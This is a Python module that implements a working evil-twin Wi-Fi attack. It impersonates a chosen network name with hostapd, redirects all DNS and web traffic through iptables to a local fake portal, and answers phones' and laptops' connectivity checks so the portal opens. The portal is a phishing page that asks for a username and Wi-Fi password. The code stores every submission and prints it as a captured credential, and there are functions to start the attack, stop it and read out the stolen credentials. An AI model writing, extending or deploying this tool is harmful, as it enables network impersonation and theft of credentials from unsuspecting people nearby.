#!/usr/bin/env python3
import os
import subprocess
import threading
import time
import glob
import json
from http.server import HTTPServer, BaseHTTPRequestHandler
from urllib.parse import parse_qs, urlparse
PORTALS_DIR = os.path.join(os.path.dirname(os.path.abspath(__file__)), 'static', 'portals')
os.makedirs(PORTALS_DIR, exist_ok=True)
_active_portal_file = None
SUCCESS_HTML = '<!DOCTYPE html>\n<html><head><meta charset="UTF-8"><title>Connecting...</title>\n<meta http-equiv="refresh" content="3;url=http://google.com">\n<style>\nbody{display:flex;align-items:center;justify-content:center;min-height:100vh;\n     background:#0f2027;color:#fff;font-family:sans-serif;text-align:center;}\n.box{padding:40px;}\n.icon{font-size:4rem;margin-bottom:16px;}\nh2{font-size:1.5rem;margin-bottom:8px;}\np{color:#aaa;font-size:0.9rem;}\n</style></head>\n<body><div class="box">\n<div class="icon">✅</div>\n<h2>Connection Established!</h2>\n<p>Redirecting internet access...</p>\n</div></body></html>'
_BUILTIN_PORTAL = '<!DOCTYPE html>\n<html><head><meta charset="UTF-8">\n<meta name="viewport" content="width=device-width, initial-scale=1.0">\n<title>Wi-Fi Security Verification</title>\n<style>\n*{{box-sizing:border-box;margin:0;padding:0;}}\nbody{{background:linear-gradient(135deg,#0f2027,#203a43,#2c5364);min-height:100vh;\ndisplay:flex;align-items:center;justify-content:center;font-family:sans-serif;}}\n.card{{background:rgba(255,255,255,0.97);border-radius:16px;padding:40px 36px;\nwidth:100%;max-width:400px;box-shadow:0 20px 60px rgba(0,0,0,0.5);}}\n.logo{{text-align:center;margin-bottom:24px;}}\n.logo-icon{{font-size:3rem;}}\nh2{{text-align:center;color:#1a1a2e;margin-bottom:6px;font-size:1.4rem;}}\np{{text-align:center;color:#666;margin-bottom:24px;font-size:0.9rem;}}\n.ssid-box{{background:#f0f4ff;border:1px solid #c8d8ff;border-radius:8px;\npadding:10px 16px;margin-bottom:20px;text-align:center;font-weight:bold;\ncolor:#3b5bdb;font-size:1rem;}}\ninput{{width:100%;padding:14px 16px;border:1.5px solid #ddd;border-radius:10px;\nfont-size:1rem;margin-bottom:14px;outline:none;}}\nbutton{{width:100%;padding:15px;background:#3b5bdb;color:#fff;border:none;\nborder-radius:10px;font-size:1rem;font-weight:bold;cursor:pointer;}}\n.footer{{margin-top:20px;text-align:center;font-size:0.78rem;color:#aaa;}}\n</style></head>\n<body><div class="card">\n<div class="logo"><div class="logo-icon">📶</div></div>\n<h2>Network Security Verification</h2>\n<p>Please enter your Wi-Fi password to maintain your connection.</p>\n<div class="ssid-box">🔒 {{SSID}}</div>\n<form method="POST" action="/login">\n<input type="text" name="username" placeholder="Username / Email" autocomplete="off">\n<input type="password" name="password" placeholder="Wi-Fi Password" autocomplete="off">\n<button type="submit">Connect →</button>\n</form>\n<div class="footer">Router authentication required.</div>\n</div></body></html>'

def list_portal_templates() -> list:
    files = []
    for path in sorted(glob.glob(os.path.join(PORTALS_DIR, '*.html'))):
        name = os.path.basename(path)
        size = os.path.getsize(path)
        files.append({'name': name, 'path': path, 'size_kb': round(size / 1024, 1), 'active': _active_portal_file == path})
    return files

def set_active_portal(filename: str) -> dict:
    global _active_portal_file
    path = os.path.join(PORTALS_DIR, os.path.basename(filename))
    if not os.path.exists(path):
        return {'status': 'error', 'msg': f'{filename} not found in portals directory'}
    _active_portal_file = path
    return {'status': 'ok', 'active': filename}

def save_portal_file(filename: str, content: str) -> dict:
    global _active_portal_file
    safe_name = os.path.basename(filename)
    if not safe_name.endswith('.html'):
        safe_name += '.html'
    path = os.path.join(PORTALS_DIR, safe_name)
    try:
        with open(path, 'w', encoding='utf-8') as f:
            f.write(content)
        _active_portal_file = path
        return {'status': 'saved', 'file': safe_name, 'active': True}
    except Exception as e:
        return {'status': 'error', 'msg': str(e)}

def delete_portal_file(filename: str) -> dict:
    global _active_portal_file
    path = os.path.join(PORTALS_DIR, os.path.basename(filename))
    try:
        os.remove(path)
        if _active_portal_file == path:
            _active_portal_file = None
        return {'status': 'deleted', 'file': filename}
    except Exception as e:
        return {'status': 'error', 'msg': str(e)}

def _get_portal_html(ssid: str) -> str:
    html = ''
    if _active_portal_file and os.path.exists(_active_portal_file):
        try:
            with open(_active_portal_file, 'r', encoding='utf-8') as f:
                html = f.read()
        except Exception:
            pass
    if not html:
        html = _BUILTIN_PORTAL
    return html.replace('{{SSID}}', ssid)
_state = {'active': False, 'ssid': '', 'channel': 6, 'iface': '', 'credentials': [], 'clients': [], 'last_error': '', 'portal_port': 8888}
_processes = {'hostapd': None, 'dnsmasq': None, 'portal': None}
_portal_thread = None
HOSTAPD_CONF = '/tmp/scr_hostapd.conf'
DNSMASQ_CONF = '/tmp/scr_dnsmasq.conf'

def _write_hostapd_conf(ssid: str, iface: str, channel: int):
    conf = f'interface={iface}\ndriver=nl80211\nssid={ssid}\nhw_mode=g\nchannel={channel}\nwmm_enabled=0\nmacaddr_acl=0\nauth_algs=1\nignore_broadcast_ssid=0\n'
    with open(HOSTAPD_CONF, 'w') as f:
        f.write(conf)

def _write_dnsmasq_conf(iface: str):
    conf = f'interface={iface}\nlisten-address=192.168.4.1\nbind-interfaces\nexcept-interface=lo\ndhcp-range=192.168.4.2,192.168.4.50,255.255.255.0,12h\ndhcp-option=3,192.168.4.1\ndhcp-option=6,192.168.4.1\nno-resolv\nno-poll\nno-hosts\naddress=/#/192.168.4.1\nlog-dhcp\n'
    with open(DNSMASQ_CONF, 'w') as f:
        f.write(conf)
_CAPTIVE_DETECT_HOSTS = {'captive.apple.com', 'www.apple.com', 'apple.com', 'appleiphonecel.com.edgekey.net', 'clients3.google.com', 'connectivitycheck.gstatic.com', 'connectivitycheck.android.com', 'connectivitycheck.google.com', 'www.msftconnecttest.com', 'www.msftncsi.com', 'msftconnecttest.com', 'msftncsi.com', 'connectivity-check.ubuntu.com', 'nmcheck.gnome.org', 'detectportal.firefox.com', 'network-test.debian.org'}
_CAPTIVE_DETECT_PATHS = {'/generate_204', '/hotspot-detect.html', '/library/test/success.html', '/ncsi.txt', '/connecttest.txt', '/check_ip', '/success.txt', '/canonical.html', '/'}
PORTAL_REDIRECT_URL = 'http://192.168.4.1:8888/portal'

class PortalHandler(BaseHTTPRequestHandler):

    def log_message(self, fmt, *args):
        pass

    def _host(self) -> str:
        return self.headers.get('Host', '').split(':')[0].lower().strip()

    def _path(self) -> str:
        return self.path.split('?')[0].rstrip('/') or '/'

    def do_GET(self):
        host = self._host()
        path = self._path()
        if path == '/portal' or host == '192.168.4.1':
            html = _get_portal_html(_state['ssid'])
            self._respond(200, html)
            return
        if host in _CAPTIVE_DETECT_HOSTS or path in _CAPTIVE_DETECT_PATHS:
            self._redirect(PORTAL_REDIRECT_URL)
            return
        self._redirect(PORTAL_REDIRECT_URL)

    def do_POST(self):
        if self._path() == '/login':
            n = int(self.headers.get('Content-Length', 0))
            raw = self.rfile.read(n).decode(errors='replace')
            params = parse_qs(raw)
            user = params.get('username', [''])[0]
            pwd = params.get('password', [''])[0]
            ip = self.client_address[0]
            cred = {'username': user, 'password': pwd, 'ip': ip, 'time': time.strftime('%H:%M:%S')}
            _state['credentials'].append(cred)
            print(f'[EVIL TWIN] CREDENTIAL CAPTURED: {cred}')
            self._respond(200, SUCCESS_HTML)
        else:
            self._redirect(PORTAL_REDIRECT_URL)

    def _redirect(self, url: str):
        body = f'<html><head><meta http-equiv="refresh" content="0;url={url}"></head><body><a href="{url}">Click here</a></body></html>'
        self.send_response(302)
        self.send_header('Location', url)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.send_header('Content-Length', str(len(body.encode())))
        self.send_header('Cache-Control', 'no-cache, no-store, must-revalidate')
        self.end_headers()
        self.wfile.write(body.encode())

    def _respond(self, code, body, location=None):
        self.send_response(code)
        if location:
            self.send_header('Location', location)
        self.send_header('Content-Type', 'text/html; charset=utf-8')
        self.send_header('Content-Length', str(len(body.encode())))
        self.send_header('Cache-Control', 'no-cache, no-store, must-revalidate')
        self.end_headers()
        self.wfile.write(body.encode())

def _setup_interface(iface: str):
    try:
        subprocess.run(['sudo', 'nmcli', 'device', 'disconnect', iface], capture_output=True, timeout=5)
        subprocess.run(['sudo', 'nmcli', 'device', 'set', iface, 'managed', 'no'], capture_output=True, timeout=5)
        time.sleep(1.0)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'down'], capture_output=True)
        subprocess.run(['sudo', 'ip', 'addr', 'flush', 'dev', iface], capture_output=True)
        time.sleep(0.3)
        subprocess.run(['sudo', 'ip', 'link', 'set', iface, 'up'], capture_output=True)
        time.sleep(0.5)
        subprocess.run(['sudo', 'ip', 'addr', 'add', '192.168.4.1/24', 'dev', iface], capture_output=True)
        time.sleep(0.3)
        r = subprocess.run(['ip', 'addr', 'show', iface], capture_output=True, text=True)
        if '192.168.4.1' not in r.stdout:
            _state['last_error'] = f'IP assignment failed for {iface}'
            return False
        return True
    except Exception as e:
        _state['last_error'] = str(e)
        return False

def _kill_conflicting_services(iface: str):
    subprocess.run(['sudo', 'pkill', '-f', f'dnsmasq.*{iface}'], capture_output=True)
    subprocess.run(['sudo', 'pkill', '-f', 'dnsmasq.*scr_dnsmasq'], capture_output=True)
    subprocess.run(['sudo', 'systemctl', 'stop', 'systemd-resolved'], capture_output=True, timeout=5)
    time.sleep(0.5)

def _setup_nat(iface_ap: str, iface_internet: str):
    try:
        with open('/proc/sys/net/ipv4/ip_forward', 'w') as f:
            f.write('1')
        port = str(_state['portal_port'])
        subprocess.run(['sudo', 'iptables', '-A', 'INPUT', '-i', iface_ap, '-p', 'udp', '--dport', '67', '-j', 'ACCEPT'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-A', 'INPUT', '-i', iface_ap, '-p', 'udp', '--dport', '53', '-j', 'ACCEPT'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-A', 'INPUT', '-i', iface_ap, '-p', 'tcp', '--dport', '53', '-j', 'ACCEPT'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-A', 'INPUT', '-i', iface_ap, '-p', 'tcp', '--dport', port, '-j', 'ACCEPT'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-A', 'INPUT', '-i', iface_ap, '-p', 'tcp', '--dport', '80', '-j', 'ACCEPT'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-A', 'POSTROUTING', '-o', iface_internet, '-j', 'MASQUERADE'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-A', 'FORWARD', '-i', iface_ap, '-o', iface_internet, '-j', 'ACCEPT'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-A', 'PREROUTING', '-i', iface_ap, '-p', 'tcp', '--dport', '80', '-j', 'DNAT', '--to-destination', f'192.168.4.1:{port}'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-A', 'PREROUTING', '-i', iface_ap, '-p', 'tcp', '--dport', '443', '-j', 'DNAT', '--to-destination', f'192.168.4.1:{port}'], capture_output=True)
    except Exception as e:
        _state['last_error'] += f' NAT: {e}'

def _teardown_nat(iface_ap: str, iface_internet: str):
    try:
        port = str(_state['portal_port'])
        for proto, dport in [('udp', '67'), ('udp', '53'), ('tcp', '53'), ('tcp', port), ('tcp', '80')]:
            subprocess.run(['sudo', 'iptables', '-D', 'INPUT', '-i', iface_ap, '-p', proto, '--dport', dport, '-j', 'ACCEPT'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-D', 'POSTROUTING', '-o', iface_internet, '-j', 'MASQUERADE'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-D', 'PREROUTING', '-i', iface_ap, '-p', 'tcp', '--dport', '80', '-j', 'DNAT', '--to-destination', f'192.168.4.1:{port}'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-t', 'nat', '-D', 'PREROUTING', '-i', iface_ap, '-p', 'tcp', '--dport', '443', '-j', 'DNAT', '--to-destination', f'192.168.4.1:{port}'], capture_output=True)
        subprocess.run(['sudo', 'iptables', '-D', 'FORWARD', '-i', iface_ap, '-o', iface_internet, '-j', 'ACCEPT'], capture_output=True)
    except Exception:
        pass

def _portal_server_thread():
    try:
        srv = HTTPServer(('0.0.0.0', _state['portal_port']), PortalHandler)
        srv.timeout = 1
        while _state['active']:
            srv.handle_request()
        srv.server_close()
    except Exception as e:
        _state['last_error'] = f'Portal server: {e}'

def start_evil_twin(ssid: str, channel: int=6, iface: str='wlan1', iface_internet: str='wlan0') -> dict:
    global _portal_thread
    if _state['active']:
        return {'status': 'error', 'msg': 'Already active. Stop first.'}
    _state['ssid'] = ssid
    _state['channel'] = channel
    _state['iface'] = iface
    _state['credentials'] = []
    _state['last_error'] = ''
    _state['active'] = True
    _write_hostapd_conf(ssid, iface, channel)
    _write_dnsmasq_conf(iface)
    _kill_conflicting_services(iface)
    ok = _setup_interface(iface)
    if not ok:
        _state['active'] = False
        return {'status': 'error', 'msg': f"Interface setup failed: {_state['last_error']}"}
    _setup_nat(iface, iface_internet)
    try:
        _processes['hostapd'] = subprocess.Popen(['sudo', 'hostapd', HOSTAPD_CONF], stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        time.sleep(2)
        if _processes['hostapd'].poll() is not None:
            out, _ = _processes['hostapd'].communicate()
            err_msg = out.decode(errors='replace')[:300] if out else 'hostapd exited immediately'
            _state['last_error'] = err_msg
            _state['active'] = False
            return {'status': 'error', 'msg': f'hostapd failed: {err_msg}'}
    except FileNotFoundError:
        _state['last_error'] = 'hostapd not found. Run: sudo apt install hostapd'
        _state['active'] = False
        return {'status': 'error', 'msg': _state['last_error']}
    try:
        _processes['dnsmasq'] = subprocess.Popen(['sudo', 'dnsmasq', '-C', DNSMASQ_CONF, '--no-daemon'], stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        time.sleep(0.8)
        if _processes['dnsmasq'].poll() is not None:
            out, _ = _processes['dnsmasq'].communicate()
            err_msg = out.decode(errors='replace')[:200] if out else 'dnsmasq exited immediately'
            _state['last_error'] += f' | dnsmasq: {err_msg}'
    except FileNotFoundError:
        _state['last_error'] += ' | dnsmasq not found. Run: sudo apt install dnsmasq'
    _portal_thread = threading.Thread(target=_portal_server_thread, daemon=True)
    _portal_thread.start()
    return {'status': 'active', 'ssid': ssid, 'channel': channel, 'iface': iface, 'portal': f"http://192.168.4.1:{_state['portal_port']}", 'warning': _state['last_error'] or None}

def stop_evil_twin(iface_internet: str='wlan0') -> dict:
    _state['active'] = False
    for name, proc in _processes.items():
        if proc:
            try:
                proc.terminate()
                proc.wait(timeout=3)
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass
            _processes[name] = None
    _teardown_nat(_state['iface'], iface_internet)
    subprocess.run(['sudo', 'systemctl', 'start', 'systemd-resolved'], capture_output=True, timeout=5)
    iface = _state.get('iface', 'wlan1')
    subprocess.run(['sudo', 'nmcli', 'device', 'set', iface, 'managed', 'yes'], capture_output=True, timeout=5)
    return {'status': 'stopped', 'credentials_captured': len(_state['credentials'])}

def is_active():
    return _state['active']

def get_credentials():
    return _state['credentials']

def get_state():
    return _state

def has_new_cred():
    return len(_state['credentials']) > 0
